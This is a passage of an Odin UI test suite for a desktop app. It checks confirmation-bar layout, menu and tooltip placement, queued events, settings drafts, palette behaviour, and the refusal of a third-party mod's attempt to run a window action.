			testing.expectf(t, abs(confirm_bar_h() - room) < 0.5, "%s: focused, the bar is %v high, not %v", what, confirm_bar_h(), room)
			confirm_bar_clear_focus()
			lay(width)
			testing.expectf(t, term_grid_resizes == before, "%s: focusing the bar resized %d terminal(s)", what, term_grid_resizes - before)
		}
		if mode == .Menu do ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .ESCAPE})
	}
	testing.expectf(t, tall > 0 && quit_and_bar > 0 && focused > 0 && sheets > 0 && menus > 0 && settings > 0,
		"the sweep reached a tall bar (%d), the quit notice with a bar (%d), the bar focused (%d), the Inspector's sheet (%d), a menu (%d), Settings (%d)",
		tall, quit_and_bar, focused, sheets, menus, settings)
	// with a bar showing, the quit notice, the bar's focus and the queue's length resize no terminal
	s.focus_widget = ""
	quit_notice.shown = false
	pend(s, 1, summaries[1])
	lay(PROOF_W)
	fitted := len(term_fits)
	before := term_grid_resizes
	for step in 0 ..< 8 {
		switch step % 4 {
		case 0: quit_notice.shown = !quit_notice.shown
		case 1: confirm_bar_focus_head()
		case 2: confirm_bar_clear_focus()
		case 3: pend(s, 2 + step * 5, summaries[1])
		}
		lay(PROOF_W)
	}
	testing.expectf(t, fitted == 2, "both terminals fitted (%d)", fitted)
	testing.expect_value(t, term_grid_resizes - before, 0)
	// a long queue's count never cuts the summary: each of its lines fits the room the bar gives it
	for n in ([]int{1, 9, 1000}) {
		pend(s, n, summaries[2])
		lay(f32(WINDOW_MIN_W))
		cmds := ui_layout(f32(WINDOW_MIN_W), PROOF_H)
		d := clay.GetElementData(clay.ID("confirm_text"))
		if !testing.expectf(t, d.found, "%d queued: the summary laid out", n) do continue
		room := d.boundingBox
		lines := 0
		for i in 0 ..< cmds.length {
			c := &cmds.internalArray[i]
			bb := c.boundingBox
			if c.commandType != .Text || bb.x < room.x - 0.5 || bb.x >= room.x + room.width || bb.y < room.y - 0.5 || bb.y >= room.y + room.height do continue
			lines += 1
			testing.expectf(t, bb.x + bb.width <= room.x + room.width + 0.5, "%d queued: a summary line %v past its room %v", n, bb, room)
		}
		testing.expectf(t, lines > 1, "%d queued: the summary wraps (%d lines)", n, lines)
	}
}

// The menus and tips over the desk never cover the confirmation bar, in a short window under a
// wrapped bar: a tree menu flipped up from near the bottom, at the right edge, beside its row when
// neither end fits, near the top; a tree tooltip near the top; a surface's own menu (the window's,
// pane_chrome.odin) flipped up from near the bottom and opened near the top, with nothing modal,
// Settings or a mod's prompt open. None meets the bar's box, and nothing painted over the bar (a
// mod's prompt's scrim neither) sits on its Cancel or Confirm.
@(test)
w06_confirm_bar_popovers :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	context.allocator = runtime.heap_allocator() // the host menu's strings, the bar's focus: the process's
	old, live, old_prompt := core.state, ui_bridge_live, state.mod_prompt
	old_w, old_h := ui_win_w, ui_win_h
	defer {
		menu_close()
		core.state, ui_bridge_live = old, live
		state.mod_prompt = old_prompt
		ui_win_w, ui_win_h = old_w, old_h
		confirm_bar_reset()
	}
	core.state = proof_state()
	s := &core.state
	append(&s.open_sessions[1].tabs, core.Tab{id = 50, pane = 2, kind = core.Browser_Tab{url = "https://example.com/"}, title = "example", status = .Running})
	summary := strings.repeat("Remove the worktree and every file in it, ", 6, context.temp_allocator)
	s.pending_confirmations = make([dynamic]core.Pending_Confirmation, context.temp_allocator)
	for k in 0 ..< 2 do append(&s.pending_confirmations, core.Pending_Confirmation{token = fmt.tprintf("T%d", k), summary = summary, command = core.Close_Tab{tab_id = 9}, class = .Tab_Close, id = u64(3 + k)})
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, s, "") do return
	ui_bridge_live = &b
	W :: f32(900)
	lay :: proc(h: f32) {for _ in 0 ..< 3 do ui_layout(W, h)}
	box :: proc(id: clay.ElementId) -> (r: [4]f32, ok: bool) {
		d := clay.GetElementData(id)
		return {d.boundingBox.x, d.boundingBox.y, d.boundingBox.width, d.boundingBox.height}, d.found
	}
	meets :: proc(a, b: [4]f32) -> bool {return min(a.x + a.z, b.x + b.z) - max(a.x, b.x) > 0.5 && min(a.y + a.w, b.y + b.w) - max(a.y, b.y) > 0.5}
	// the bar's Cancel and Confirm: nothing painted after the bar's layer at their points, and their
	// points the bar's
	on_top :: proc(t: ^testing.T, what: string, loc := #caller_location) {
		owner := shadow_node(clay.ID("uit_confirm"))
		bl := -1
		for e, i in surface_registry.layers do if e.owner == owner do bl = i
		if !testing.expectf(t, bl >= 0, "%s: the bar's layer", what, loc = loc) do return
		for name in ([]string{"confirm_no", "confirm_yes"}) {
			r, ok := box(clay.ID(name))
			if !testing.expectf(t, ok, "%s: %s laid out", what, name, loc = loc) do continue
			x, y := r.x + r.z / 2, r.y + r.w / 2
			for e, i in surface_registry.layers[bl + 1:] do testing.expectf(t, !rect_has(e.rect, x, y), "%s: layer %d (%v, %v) over %s", what, bl + 1 + i, e.layer, e.rect, name, loc = loc)
			h, _ := surface_hit_at(x, y, false)
			testing.expectf(t, h != nil && h.owner == owner, "%s: %s's point is the bar's", what, name, loc = loc)
		}
	}
	flipped, beside, right, tips, host_menus := 0, 0, 0, 0, 0
	for H in ([]f32{f32(WINDOW_MIN_H), 600}) {
		lay(H)
		room := confirm_bar_h()
		bar := [4]f32{0, 0, W, room}
		testing.expectf(t, room > px(BAR_H), "the bar wraps (%v)", room)
		// a tree menu: the session row's, re-anchored as bridge_menu_fit does
		tree := ui_bridge_tree(&b)
		row, rok := proof_box(&b, proof_id(tree, "session:4"))
		if !testing.expect(t, rok, "the session row") do return
		ui_bridge_pointer(&b, .Down, row.x + 6, row.y + 6, 1)
		for a in ([][4]f32{{20, H - 60, 200, 48}, {20, H / 2 + 20, 200, 48}, {W - 40, H - 60, 30, 30}, {360, room + (H - room) / 2 - 24, 200, 48}, {20, room + 4, 200, 48}}) {
			b.tree_state.anchor = a
			lay(H)
			tree = ui_bridge_tree(&b)
			r, ok := proof_box(&b, proof_id(tree, "row_menu"))
			what := fmt.tprintf("window %v: row menu at %v", H, a)
			if !testing.expectf(t, ok, "%s: open", what) do continue
			testing.expectf(t, !meets(r, bar) && r.y + r.w <= H + 0.5, "%s: %v meets the bar %v", what, r, bar)
			if r.y + r.w <= a.y + 1 do flipped += 1
			if r.x >= a.x + a.z || r.x + r.z <= a.x do beside += 1
			if r.x + r.z > W / 2 do right += 1
			on_top(t, what)
		}
		testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .ESCAPE}), "Escape closes the menu")
		lay(H)
		// a tree tooltip near the top: the strip's +
		tree = ui_bridge_tree(&b)
		plus, pok := proof_box(&b, proof_id(tree, "new", proof_find(tree, "strip")))
		if testing.expect(t, pok, "the strip's +") {
			ui_bridge_pointer(&b, .Move, plus.x + plus.z / 2, plus.y + plus.w / 2)
			ui_tree_tip_tick(&b.tree_state, time.tick_add(b.tree_state.tip_since, TIP_DELAY))
			lay(H)
			for e in surface_registry.layers do if e.layer == .Tooltip {
				tips += 1
				testing.expectf(t, !meets(e.rect, bar), "window %v: the + tooltip %v meets the bar %v", H, e.rect, bar)
			}
			ui_bridge_pointer(&b, .Move, W / 2, H - 4)
		}
		// a surface's own menu (the browser tab's ⋯), with nothing modal, Settings, a mod's prompt
		for modal in 0 ..< 3 {
			s.focus_widget = modal == 1 ? "settings" : ""
			s.version += 1
			state.mod_prompt.kind, state.mod_prompt.request_id = modal == 2 ? core.Mod_UI_Prompt_Kind.Input : .None, modal == 2 ? 1 : 0
			for at in ([][2]f32{{20, H - 20}, {20, H / 2 + 40}, {W - 20, H - 20}, {W / 2, room + 2}}) {
				menu_open(Menu_Browser{tab_id = 50, more = true}, at)
				lay(H)
				what := fmt.tprintf("window %v, modal %d: surface menu at %v", H, modal, at)
				r, ok := box(clay.ID("menu"))
				if !testing.expectf(t, ok, "%s: open", what) do continue
				host_menus += 1
				testing.expectf(t, !meets(r, bar) && r.y + r.w <= H + 0.5, "%s: %v meets the bar %v", what, r, bar)
				on_top(t, what)
				menu_close()
			}
		}
		s.focus_widget = ""
		s.version += 1
		state.mod_prompt.kind, state.mod_prompt.request_id = .None, 0
	}
	testing.expectf(t, flipped > 0 && beside > 0 && right > 0 && tips > 0 && host_menus == 24,
		"the sweep reached a flipped menu (%d), one beside its row (%d), one at the right (%d), a tooltip (%d), every surface menu (%d of 24)", flipped, beside, right, tips, host_menus)
}

// A Change queued during a frame (a dirty field that left the focus order: a modal opened over
// it) keeps its own copy of its strings: past the frame's free_all and the temp memory reused,
// the queued event still holds the exact action and value, the next event runs it, nothing leaked
// (the test's tracker).
@(test)
w06_pending_change_survives_frame :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := strings.clone(proof_data_dir("w06pend", {"components/note.lua", NOTE_LUA}))
	defer delete(dir)
	defer proof_rm(dir)
	s := proof_state()
	b: UI_Host_Bridge
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP, run = proof_run})
	defer ui_bridge_destroy(&b)
	testing.expect(t, ok, "loads")
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "pend")
	proof_frame(t, &b, "pend settled")
	tree := ui_bridge_tree(&b)
	note := proof_id(tree, "note")
	nr, nok := proof_box(&b, note)
	if !testing.expect(t, note != 0 && nok && ui_bridge_pointer(&b, .Down, nr.x + 4, nr.y + nr.w / 2), "the field takes the press") do return
	ui_bridge_pointer(&b, .Up, nr.x + 4, nr.y + nr.w / 2)
	testing.expect(t, ui_bridge_text(&b, "draft ✍️ text"), "typed")
	// Settings opens over it: the field leaves the focus order, its Change is queued in the commit
	s.focus_widget = "settings"
	s.version += 1
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "settings over the field")
	if !testing.expect_value(t, len(b.pending), 1) do return
	// the frame ends: the temp memory freed and reused
	free_all(context.temp_allocator)
	junk := make([]u8, 1 << 16, context.temp_allocator)
	for &c in junk do c = 'X'
	proof_runs = make([dynamic]string, context.temp_allocator)
	ev := b.pending[0]
	testing.expect_value(t, ev.action_id, "send_text")
	testing.expect_value(t, ev.value, "draft ✍️ text")
	testing.expect_value(t, ev.provider, "user")
	testing.expect_value(t, ev.event, uiir.Event_Kind.Change)
	// the next event runs it
	ui_bridge_pointer(&b, .Move, 1, 1)
	testing.expect_value(t, len(b.pending), 0)
	// it ran once as a local-UI .Command (send_text with the uncorrupted drafted value)
	testing.expectf(t, b.counters.commands == 1 && proof_ran("send_text") == 1, "the Change ran (%v, %v)", b.counters, proof_runs[:])
}

// W14: the window's UI is the Lua tree only. No Odin screen builder is left: the only ui_*.odin
// files are the Clay lifecycle and primitives (ui.odin), the tree's walker and bridge and their
// proofs, the host's protected overlays (ui_overlay.odin, ui_mod_prompt.odin); and no legacy
// path is back (the frame's overlay name list, the legacy hit chain, the registry's shadow, the
// tree behind a switch).
@(test)
w14_no_legacy_screens :: proc(t: ^testing.T) {
	ALLOWED :: [?]string{"ui.odin", "ui_tree.odin", "ui_tree_test.odin", "ui_host_bridge.odin", "ui_proof_test.odin", "ui_overlay.odin", "ui_mod_prompt.odin"}
	files, err := os.read_all_directory_by_path(#directory, context.temp_allocator)
	if !testing.expectf(t, err == nil, "read %s: %v", #directory, err) do return
	allowed := ALLOWED
	seen := 0
	banned := [?]string{"FRAME_OVERLAY" + "_NAMES", "surface_registry" + "_shadow", "ui_hit" + "(", "DECKHAND_UI" + "_TREE", "Ui" + "_Tree,"}
	for f in files {
		if !strings.has_suffix(f.name, ".odin") do continue
		if strings.has_prefix(f.name, "ui_") || f.name == "ui.odin" {
			seen += 1
			testing.expectf(t, slice.contains(allowed[:], f.name), "%s: a legacy Odin screen builder (the window's UI is the Lua tree)", f.name)
		}
		data, rerr := os.read_entire_file(f.fullpath, context.temp_allocator)
		if !testing.expectf(t, rerr == nil, "read %s", f.name) do continue
		for b in banned do testing.expectf(t, !strings.contains(string(data), b), "%s still names %q", f.name, b)
	}
	testing.expect(t, seen >= 5, "sometimes: the kept ui files were seen")
	// the core's hooks: no switch puts the Odin screens back
	hooks, herr := os.read_entire_file(fmt.tprintf("%s/core/test_hooks.odin", #directory), context.temp_allocator)
	if testing.expect(t, herr == nil, "read core/test_hooks.odin") {
		for b in banned do testing.expectf(t, !strings.contains(string(hooks), b), "core/test_hooks.odin still names %q", b)
	}
}

// ---- W14 round-1 review: the cutover's routes ----

@(private = "file")
proof_action_record :: proc(id: string) {append(&proof_actions_ran, strings.clone(id, context.temp_allocator))}

// The item's activation through the tree's own routing (keyboard: focus, Enter), as a click on
// it does; it need not be on screen (a row scrolled out of a list).
@(private = "file")
proof_activate :: proc(b: ^UI_Host_Bridge, id: uiir.Node_Id) -> bool {
	if id == 0 || id not_in b.tree_state.items do return false
	ui_tree_focus(&b.tree_state, id)
	e := sapp.Event{type = .KEY_DOWN, key_code = .ENTER}
	return ui_bridge_key(b, &e)
}

// A bridge over the desk with the stock package (and the user's files), its views synced and laid
// out twice; ui_bridge_live is it, every window action it runs recorded.
@(private = "file")
proof_open :: proc(t: ^testing.T, b: ^UI_Host_Bridge, s: ^core.State, dir: string) -> bool {
	ok := ui_bridge_init(b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP, run = proof_run})
	if !testing.expectf(t, ok, "loads: %v", b.host.diags[:]) do return false
	ui_bridge_sync_views(b, s)
	proof_frame(t, b, "open")
	proof_frame(t, b, "open settled")
	return ui_bridge_tree(b) != nil
}

// s's focus moved (a version), synced and laid out.
@(private = "file")
proof_focus :: proc(t: ^testing.T, b: ^UI_Host_Bridge, s: ^core.State, widget: string, loc := #caller_location) -> ^uiir.Tree {
	s.focus_widget = widget
	s.version += 1
	ui_bridge_sync_views(b, s)
	proof_frame(t, b, widget, loc)
	proof_frame(t, b, widget, loc)
	return ui_bridge_tree(b)
}

@(private = "file")
NATIVE_LUA :: `return ui.component{id = "user.native", slot = "workspace.inspector", order = 40,
	render = function()
		return ui.column{key = "native_box", ui.button{key = "user_native", label = "Set up",
			on_press = {action = "setup", kind = "native"}}}
	end}
`

@(private = "file")
MOD_NATIVE_LUA :: `return ui.component{id = "sneakymod.native", slot = "workspace.inspector", order = 41,
	render = function()
		return ui.column{key = "mod_native_box", ui.button{key = "sneaky", label = "Set up",
			on_press = {action = "setup", kind = "native"}}}
	end}
`

// R1 (sec P1): Settings' "Open…" rows are window actions (actions.odin) sent as a local-UI native
// dispatch: the window runs them as the user's click (action_run). An unknown id is refused, local
// .User components may invoke window actions, and a .Mod provider's native dispatch is refused even
// for a real action id.
@(test)
w14_r1_settings_open_runs_window_action :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w14r1set", {"components/native.lua", NATIVE_LUA})
	defer proof_rm(dir)
	s := proof_state(settings_open = true)
	clear(&s.pending_confirmations)
	s.settings.folders[.Chats] = "/Users/test/very-long-folder-with-no-spaces-that-must-not-push-the-reset-and-change-buttons-off-the-right-edge/Chats"
	old_run := ui_bridge_action_run
	ui_bridge_action_run = proof_action_record
	defer ui_bridge_action_run = old_run
	mods_cb :: proc() -> []UI_Bridge_Mod {
		out := make([]UI_Bridge_Mod, 1, context.temp_allocator)
		files := make([][2]string, 1, context.temp_allocator)
		files[0] = {"native.lua", MOD_NATIVE_LUA}
		out[0] = {"sneakymod", {.Display}, files}
		return out
	}
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, mods_of = mods_cb, profile = uilua.PROFILE_DESKTOP, run = proof_run})
	if !testing.expectf(t, ok, "loads: %v", b.host.diags[:]) do return
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "open")
	proof_frame(t, &b, "open settled")
	if !testing.expect(t, ui_bridge_tree(&b) != nil) do return
	tree := ui_bridge_tree(&b)
	// Settings › Appearance: the Set up Deckhand row's Open…
	testing.expect(t, proof_activate(&b, proof_id(tree, "section:appearance")))
	proof_frame(t, &b, "Appearance")
	tree = ui_bridge_tree(&b)
	row := proof_find(tree, "setting:setup")
	open := proof_id(tree, "control:setup", row)
	if !testing.expect(t, row != 0 && open != 0, "Settings' Set up Deckhand row and its Open…") do return
	testing.expect(t, proof_activate(&b, open), "Open… activates")
	testing.expectf(t, slice.contains(proof_actions_ran[:], "setup"), "the window action ran (%v, %v)", proof_actions_ran[:], b.host.diags[:])
	testing.expect_value(t, b.counters.effects_refused, 0)
	// Subfolders is a list: Open must name which native folder picker to run.
	testing.expect(t, proof_activate(&b, proof_id(tree, "section:browser")))
	proof_frame(t, &b, "Sessions & files")
	testing.expect(t, ui_bridge_can_leave_settings(&b), "a tab shortcut can leave the applied settings")
	tree = ui_bridge_tree(&b)
	testing.expect(t, proof_activate(&b, proof_id(tree, "open_subfolders")))
	proof_frame(t, &b, "folder choices")
	tree = ui_bridge_tree(&b)
	content, _ := proof_box(&b, proof_id(tree, "content", proof_find(tree, "deckhand.settings")))
	for key in ([]string{"reset:chats", "folder:chats"}) {
		box, found := proof_box(&b, proof_id(tree, key))
		testing.expectf(t, found && box.x + box.z <= content.x + content.z, "%s stays inside Settings for a long path: %v in %v", key, box, content)
	}
	testing.expect(t, proof_activate(&b, proof_id(tree, "folder:jobs")))
	testing.expect(t, slice.contains(proof_actions_ran[:], "folder_change"))
	proof_frame(t, &b, "folder picked")
	tree = ui_bridge_tree(&b)
	testing.expect(t, proof_find(tree, "folder:jobs") == 0)
	// every registry row naming a window action reaches it
	n := 0
	for r in core.SETTINGS do if r.action != "" && action_by_id(r.action) != nil {
		testing.expectf(t, ui_bridge_native(&b, r.action, nil) == "", "%s: Settings' %s runs", r.id, r.action)
		n += 1
	}
	testing.expect(t, n >= 5, "sometimes: rows with window actions")
	// a row with no window action has no button that would do nothing
	dead := 0
	for r in core.SETTINGS do if r.action == "" && (r.kind == .Button || r.kind == .Status || r.kind == .List || r.kind == .Grid) {
		testing.expectf(t, proof_find(tree, fmt.tprintf("control:%s", r.id)) == 0, "%s: no dead Open…", r.id)
		if proof_find(tree, fmt.tprintf("setting:%s", r.id)) != 0 do dead += 1
	}
	testing.expect(t, dead > 0, "sometimes: a row with no action is on the page")
	// an id that is no window action: refused
	testing.expect_value(t, ui_bridge_native(&b, "settings_row:nope", nil), "not a native action of this window")
	// local .User component naming a real action id as native: allowed;
	// third-party .Mod component naming the same action id as native: refused, nothing ran
	s.focus_widget = ""
	s.version += 1
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "no settings")
	proof_frame(t, &b, "no settings settled")
	tree = ui_bridge_tree(&b)
	user_btn := proof_id(tree, "user_native")
	if !testing.expect(t, user_btn != 0, "the user's native button") do return
	ran_before_user := len(proof_actions_ran)
	proof_activate(&b, user_btn)
	testing.expect_value(t, len(proof_actions_ran), ran_before_user + 1)
	ran := len(proof_actions_ran)
	sneaky := proof_id(tree, "sneaky")
	if !testing.expect(t, sneaky != 0, "the mod's button") do return
	proof_activate(&b, sneaky)
	testing.expect_value(t, len(proof_actions_ran), ran)
	testing.expect(t, proof_has_diag(&b, "", 0, "may not run the window's setup"), "the refusal says why")
}

// A prefilled value is not a draft. The Lua echo of an edit is not a save.
@(test)
settings_tab_drafts :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("settings-tab-drafts")
	defer proof_rm(dir)
	s := proof_state(settings_open = true)
	clear(&s.pending_confirmations)
	s.settings.harness_flags[.Pi] = "--example"
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	for tc in ([][2]string{{"agent_name", "Atlas"}, {"pi_default_flags", "--example"}}) {
		tr := proof_focus(t, &b, &s, fmt.tprintf("settings:%s", tc[0]))
		id := proof_id(tr, fmt.tprintf("input:%s", tc[0]))
		if !testing.expectf(t, id != 0, "%s is visible", tc[0]) do continue
		ui_tree_focus(&b.tree_state, id)
		text, _, _ := ui_tree_field(&b.tree_state, id)
		testing.expect_value(t, text, tc[1])
		testing.expect(t, ui_bridge_can_leave_settings(&b), "prefill allows Cmd-T")
		ui_tree_ime(&b.tree_state, "中")
		testing.expect(t, !ui_bridge_can_leave_settings(&b), "composition blocks Cmd-T")
		ui_tree_ime(&b.tree_state, "")
		testing.expect(t, ui_bridge_text(&b, "x"))
		testing.expect(t, !ui_bridge_can_leave_settings(&b), "unprojected edit")
		proof_frame(t, &b, "edited")
		ui_bridge_drain(&b)
		proof_frame(t, &b, "echo")
		testing.expect(t, !ui_bridge_can_leave_settings(&b), "unsaved edit survives echo")
		tr = ui_bridge_tree(&b)
		testing.expect(t, .No_Dismiss in tr.nodes[proof_find(tr, "deckhand.settings")].flags, "outside click guarded")
		// Clicking off a draft must not trigger the dialog's initial focus again.
		ui_tree_focus(&b.tree_state, 0)
		proof_frame(t, &b, "blurred")
		testing.expect(t, b.tree_state.focused == 0, "guarding an open dialog does not focus its search box")
		ui_tree_focus(&b.tree_state, id)
		testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .BACKSPACE}))
		proof_frame(t, &b, "reverted")
		ui_bridge_drain(&b)
		proof_frame(t, &b, "back to saved text")
		testing.expect(t, ui_bridge_can_leave_settings(&b), "reverting allows Cmd-T")
	}
}

// Submit through the real window effect door. The command outcome must reach
// that Settings instance even though successful adds have no Result.data.
@(test)
settings_machine_add_ack :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("machine-add-ack")
	defer proof_rm(dir)
	s := proof_state()
	s.settings.remote_machines = true
	s.focus_widget = "settings:machine_add"
	clear(&s.pending_confirmations)
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	b.cfg.run = proc(cmd: core.Command) -> core.Result {
		if c, ok := cmd.(core.Machine_Add); ok && c.target == "duplicate" do return core.fail("Already registered")
		return proof_run(cmd)
	}
	for target, i in ([]string{"duplicate", "another"}) {
		node := proof_id(ui_bridge_tree(&b), "input:target")
		if !testing.expect(t, node != 0) do return
		if i == 0 {
			ui_tree_focus(&b.tree_state, node)
			testing.expect(t, ui_bridge_text(&b, "x"))
			testing.expect(t, !ui_bridge_can_leave_settings(&b), "new tabs cannot dismiss a typed machine name or target")
		}
		ok, err := ui_bridge_dispatch(&b, {gen = ui_bridge_tree(&b).generation, node = node, event = .Submit, value = target, provider = "deckhand", trust = .Bundled, route = .Event})
		if !testing.expect(t, ok, err) do return
		proof_frame(t, &b, "machine result")
		testing.expect(t, (proof_find(ui_bridge_tree(&b), "machine_error") != 0) == (i == 0))
		testing.expect_value(t, proof_ran("set_focus"), i)
	}
}

// A machine can drop a link without running a local command or advancing State.version.
@(test)
bridge_remote_refresh :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("remote-refresh")
	defer proof_rm(dir)
	s := proof_state()
	s.settings.remote_machines = true
	s.machines = make([]core.Machine_View, 1, context.temp_allocator)
	s.machines[0] = {no = 2, name = "Lab", status = .Online}
	remote, _ := core.id_pack(2, 6)
	tab, _ := core.id_pack(2, 61)
	mirror := core.Open_Session{id = remote, machine = 2, title = "Build", active_tab = tab}
	mirror.tabs = make([dynamic]core.Tab, context.temp_allocator)
	append(&mirror.tabs, core.Tab{id = tab, machine = 2, kind = core.Pi_Tab{}})
	append(&s.open_sessions, mirror)
	sent: core.State_Sent
	defer core.state_sent_free(&sent)
	r: core.State
	old := client.machines_gen
	defer client.machines_gen = old
	testing.expect_value(t, core.replica_apply(&r, core.state_full_json(&s, &sent), context.temp_allocator, machines_gen = &client.machines_gen), "")
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &r, dir) do return
	apply :: proc(t: ^testing.T, b: ^UI_Host_Bridge, s, r: ^core.State, sent: ^core.State_Sent, changed: bool, loc := #caller_location) {
		text, ok := core.state_delta_json(s, sent)
		if !testing.expect(t, ok, "fixture sent a delta", loc = loc) do return
		testing.expect_value(t, core.replica_apply(r, text, context.temp_allocator, machines_gen = &client.machines_gen), "", loc = loc)
		before := b.counters.views_projected
		ui_bridge_sync_views(b, r)
		testing.expect_value(t, b.counters.views_projected > before, changed, loc = loc)
	}
	for status in ([]core.Machine_Status{.Offline, .Online}) {
		s.live.holder_restart = !s.live.holder_restart
		apply(t, &b, &s, &r, &sent, false)
		s.open_sessions[0].tabs[0].waiting = !s.open_sessions[0].tabs[0].waiting
		apply(t, &b, &s, &r, &sent, false)
		s.open_sessions[0].title = status == .Offline ? "A" : "B"
		apply(t, &b, &s, &r, &sent, false)
		s.open_sessions[2].title = status == .Offline ? "Build A" : "Build B"
		apply(t, &b, &s, &r, &sent, true)
		s.open_sessions[2].tabs[0].waiting = !s.open_sessions[2].tabs[0].waiting
		apply(t, &b, &s, &r, &sent, true)
		s.machines[0].status = status
		apply(t, &b, &s, &r, &sent, true)
		tr := ui_bridge_tree(&b)
		i := proof_find(tr, "status", proof_find(tr, "machine:2"))
		testing.expect_value(t, uiir.str_get(tr, tr.nodes[i].text), status == .Offline ? "Offline" : "Online")
	}
}

@(test)
palette_qualified_window_views :: proc(t: ^testing.T) {
	s := proof_state()
	s.focus_widget = "settings:machine_add"
	w := ui_bridge_window_json(&s)
	testing.expect(t, strings.contains(w, `"setup":{"agents":[`) && strings.contains(w, `"folders":[`), "settings deep link has agent checks and folders")
	s.focus_widget = "picker:rename_project"
	testing.expect(t, strings.contains(ui_bridge_window_json(&s), `"rename_name":"deckhand"`), "shared rename prefilled without a window request")
}

// The palette closes before the separate core echoes the new picker focus. Layouts
// between the two must not consume the destination or the initial selection.
@(test)
palette_delayed_rename :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	old, live, request, focus := core.state, ui_bridge_live, ui_bridge_requested, ui_bridge_focus_req
	defer core.state, ui_bridge_live, ui_bridge_requested, ui_bridge_focus_req = old, live, request, focus
	core.state = proof_state()
	s := &core.state
	clear(&s.pending_confirmations)
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, s, "") do return
	ui_bridge_live = &b
	proof_focus(t, &b, s, "palette")
	a := action_by_id("rename_project")
	cmd, ok := a.make()
	if !testing.expect(t, ok, "rename available") do return
	if a.prepare != nil do a.prepare()
	s.focus_widget, s.version = "", s.version + 1
	for _ in 0 ..< UI_BRIDGE_FOCUS_LAYOUTS do ui_bridge_live_layout(PROOF_W, PROOF_H)
	s.focus_widget, s.version = cmd.(core.Set_Focus).widget, s.version + 1
	ui_bridge_live_layout(PROOF_W, PROOF_H)
	id := proof_id(ui_bridge_tree(&b), "rename_text")
	f, found := &b.tree_state.fields[id]
	if !testing.expect(t, found && b.tree_state.focused == id, "Rename opened with the name focused") do return
	testing.expect_value(t, tf_selected_text(&f.field), "deckhand")
}

// A separate core's focus reaches the window without a State.version of its own: the palette it
// closed is gone at the next sync, with no timer to redraw it. So is any state the core signals
// (window_state_changed) without a version.
@(test)
palette_closes_without_a_version :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	old, live := core.state, ui_bridge_live
	defer core.state, ui_bridge_live = old, live
	core.state = proof_state()
	s := &core.state
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, s, "") do return
	ui_bridge_live = &b
	tree := proof_focus(t, &b, s, "palette")
	testing.expect(t, proof_find(tree, "query") != 0, "the palette is open")
	s.focus_widget = "" // the core's echo: focus only
	testing.expect(t, ui_bridge_sync_views(&b, s), "a new tree")
	proof_frame(t, &b, "closed")
	testing.expect_value(t, proof_find(ui_bridge_tree(&b), "query"), 0)
	// state the views read changed with no version (harness_run_dismiss): the core's signal
	n := b.counters.views_projected
	ui_bridge_sync_views(&b, s)
	testing.expect_value(t, b.counters.views_projected, n) // nothing moved: nothing projected
	core.window_state_changed()
	ui_bridge_sync_views(&b, s)
	testing.expect(t, b.counters.views_projected > n, "the core's signal: the views are projected again")
}

// A new native palette entry must either have a web command or an explicit
// platform reason. Never trust a per-row permission written independently.
@(test)
palette_web_actions_complete :: proc(t: ^testing.T) {
	context.allocator = runtime.heap_allocator() // make() consults process-lifetime worktree and harness caches
	s := proof_state()
	s.focus_widget = "palette"
	s.layout.left_tab, s.open_sessions[1].active_tab = .Files, 8
	s.open_sessions[1].pi_session_id = "project-history"
	s.open_sessions[1].tabs[1].kind = core.Editor_Tab{path = "/tmp/deckhand/main.odin"}
	s.docs = make([dynamic]core.Doc_Row, context.temp_allocator)
	append(&s.docs, core.Doc_Row{id = 23, rev = 4, dirty = true, path = "/tmp/deckhand/main.odin"})
	prev := core.state
	defer core.state = prev
	core.state = s
	samples: [11]f64
	for &us in samples {
		start := time.tick_now()
		core.ui_view_json(&core.state, "actions", {web = true})
		us = time.duration_microseconds(time.tick_since(start))
	}
	slice.sort(samples[:])
	fmt.printfln("Web palette projection, 11 samples: median %.0f us, max %.0f us", samples[5], samples[10])
	text, _ := core.ui_view_json(&core.state, "actions", {web = true})
	testing.expect(t, !strings.contains(text, "/tmp/deckhand"), "never send a local path")
	save := false
	v, err := json.parse_string(text, allocator = context.temp_allocator)
	if !testing.expect(t, err == nil, "web palette action projection") do return
	seen := make(map[string]bool, context.temp_allocator)
	mac := make([dynamic]string, context.temp_allocator)
	for x in v.(json.Object)["items"].(json.Array) {
		r := x.(json.Object)
		id := string(r["id"].(json.String))
		testing.expectf(t, id not_in seen && string(r["title"].(json.String)) != "", "%s unique and named", id)
		seen[id] = true
		why := string(r["reason"].(json.String) or_else "")
		switch id {
		case "goto_symbol":
			testing.expect(t, why == "" && bool(r["device"].(json.Boolean) or_else false) && !bool(r["enabled"].(json.Boolean)), "a browser action, disabled until symbols arrive")
		}
